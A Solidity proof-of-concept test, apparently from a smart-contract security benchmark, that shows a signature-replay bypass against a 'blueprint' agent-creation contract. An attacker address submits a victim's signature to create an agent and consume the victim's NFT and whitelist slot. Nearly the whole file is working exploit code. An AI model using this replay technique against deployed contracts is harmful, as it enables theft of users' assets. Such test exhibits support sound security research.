// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L07_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant TOKEN_ID_1 = 1;
    uint256 constant TOKEN_ID_2 = 2;
    bytes32 constant PROJECT_ID_1 = keccak256("project-1");
    bytes32 constant PROJECT_ID_2 = keccak256("project-2");
    string constant BASE64_1 = "base64-proposal-1";
    string constant BASE64_2 = "base64-proposal-2";
    string constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupVictimAndFirstAgent(victim);

        bytes memory sig = _signSecondProject();
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            PROJECT_ID_2,
            BASE64_2,
            address(0),
            SERVER_URL,
            sig,
            TOKEN_ID_2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserSecondAgentViaSigReplay", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(TOKEN_ID_2)), 2, "tokenId2 not consumed");
        assertEq(uint256(blueprint.whitelistUsers(victim)), 2, "victim whitelist status not Pickup");
    }

    function _setupVictimAndFirstAgent(address victim) private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, TOKEN_ID_1);
        nft.mint(victim, TOKEN_ID_2);
        blueprint.addWhitelistAddress(victim);

        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(
            PROJECT_ID_1, BASE64_1, address(0), SERVER_URL, TOKEN_ID_1
        );

        assertEq(uint256(blueprint.whitelistUsers(victim)), 2, "first agent not created");
    }

    function _signSecondProject() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID_2, BASE64_2, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
